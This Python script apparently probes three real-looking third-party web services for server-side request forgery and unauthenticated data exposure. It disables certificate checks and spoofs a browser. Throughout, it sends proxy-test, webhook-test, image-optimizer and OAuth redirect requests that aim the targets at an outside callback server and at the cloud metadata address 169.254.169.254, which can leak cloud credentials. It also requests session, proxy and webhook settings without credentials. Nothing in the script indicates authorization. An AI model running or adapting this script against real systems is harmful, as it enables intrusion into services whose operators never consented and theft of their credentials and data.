#!/usr/bin/env python3
import json, time, urllib.request, urllib.error, ssl

ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

def call(method, url, headers=None, body=None, timeout=25, maxb=60000):
    h = {"User-Agent": UA, "Accept": "*/*"}
    if headers: h.update(headers)
    data = None
    if body is not None:
        data = body.encode() if isinstance(body, str) else body
        h.setdefault("Content-Type", "application/json")
    req = urllib.request.Request(url, data=data, headers=h, method=method)
    t = time.time()
    try:
        r = urllib.request.urlopen(req, timeout=timeout, context=ctx)
        b = r.read(maxb); code = r.status; hd = dict(r.headers)
    except urllib.error.HTTPError as e:
        code = e.code; hd = dict(e.headers or {})
        try: b = e.read(maxb)
        except Exception: b = b""
    except Exception as e:
        return {"m": method, "u": url, "code": 0, "dt": round(time.time()-t, 2), "err": str(e)[:180]}
    return {"m": method, "u": url, "code": code, "dt": round(time.time()-t, 2),
            "ct": hd.get("Content-Type", "")[:40], "loc": hd.get("Location", ""),
            "len": len(b), "body": b[:500].decode("utf-8", "replace")}

def P(tag, r):
    print(tag, json.dumps(r, ensure_ascii=False)[:900], flush=True)

RG = "https://richguyone.com"
RG_H = {"Origin": RG, "Referer": RG + "/"}
GH = "https://g.hotkey.top"
GH_H = {"Origin": GH, "Referer": GH + "/"}
K1 = "https://1keys.ai"
HUB = "http://176.53.158.34"

P("A1 root", call("GET", RG + "/", timeout=30))
P("A2 proxy get no-origin", call("GET", RG + "/api/kvtgemeni/google/proxy?taskId=1", timeout=25))
P("A3 proxy get origin", call("GET", RG + "/api/kvtgemeni/google/proxy?taskId=1", RG_H, timeout=25))
P("A4 proxy-test hub", call("POST", RG + "/api/kvtgemeni/google/proxy-test", RG_H,
    json.dumps({"taskId": 1, "protocol": "http", "proxyUrl": HUB + ":80"}), timeout=30))
P("A5 proxy-test hub acct", call("POST", RG + "/api/kvtgemeni/google/proxy-test", RG_H,
    json.dumps({"taskId": 1, "accountId": 1, "protocol": "http", "proxyUrl": HUB + ":80"}), timeout=30))
P("A6 proxy-test imds", call("POST", RG + "/api/kvtgemeni/google/proxy-test", RG_H,
    json.dumps({"taskId": 1, "protocol": "http", "proxyUrl": "http://169.254.169.254:80"}), timeout=30))
P("A7 webhook-test", call("POST", RG + "/api/kvtgemeni/google/webhook-test", RG_H,
    json.dumps({"taskId": 1, "platform": "telegram", "webhookUrl": HUB + "/api/x/ssrf-245614-wh1",
                "chatId": "1", "secret": "", "keyword": ""}), timeout=30))
P("A8 webhook-test feishu", call("POST", RG + "/api/kvtgemeni/google/webhook-test", RG_H,
    json.dumps({"taskId": 1, "platform": "feishu", "webhookUrl": HUB + "/api/x/ssrf-245614-wh2"}), timeout=30))
P("A9 next-image hub", call("GET", RG + "/_next/image?url=http%3A%2F%2F176.53.158.34%2Fapi%2Fx%2Fssrf-245614-img&w=64&q=75", timeout=25))
P("A10 next-image imds", call("GET", RG + "/_next/image?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F&w=64&q=75", timeout=25))

P("B1 turnstile", call("GET", GH + "/api/turnstile-config", timeout=25))
P("B2 gurl", call("GET", GH + "/api/auth/google/url", timeout=25))
P("B3 gurl redirect", call("GET", GH + "/api/auth/google/url?redirect_uri=http%3A%2F%2F176.53.158.34%2Fapi%2Fx%2Fssrf-245614-gred", timeout=25))
P("B4 proxies", call("GET", GH + "/api/proxies", timeout=25))
P("B5 proxy-check", call("POST", GH + "/api/proxies/check", GH_H,
    json.dumps({"ids": [1]}), timeout=25))
P("B6 proxy-check inline", call("POST", GH + "/api/proxies/check", GH_H,
    json.dumps({"protocol": "http", "host": "176.53.158.34", "port": 80}), timeout=25))
P("B7 gemini-test", call("GET", GH + "/api/gemini-test", timeout=25))
P("B8 gemini-test post", call("POST", GH + "/api/gemini-test", GH_H,
    json.dumps({}), timeout=25))
P("B9 session", call("GET", GH + "/api/session", timeout=25))
P("B10 webhook-settings", call("GET", GH + "/api/webhook-settings", timeout=25))

P("C1 me", call("GET", K1 + "/api/auth/me", timeout=30))
P("C2 oauth url", call("GET", K1 + "/api/user/oauth/url?mode=vt", timeout=30))
P("C3 root", call("GET", K1 + "/", timeout=40, maxb=2000))
print("DONE-245614-P1", flush=True)
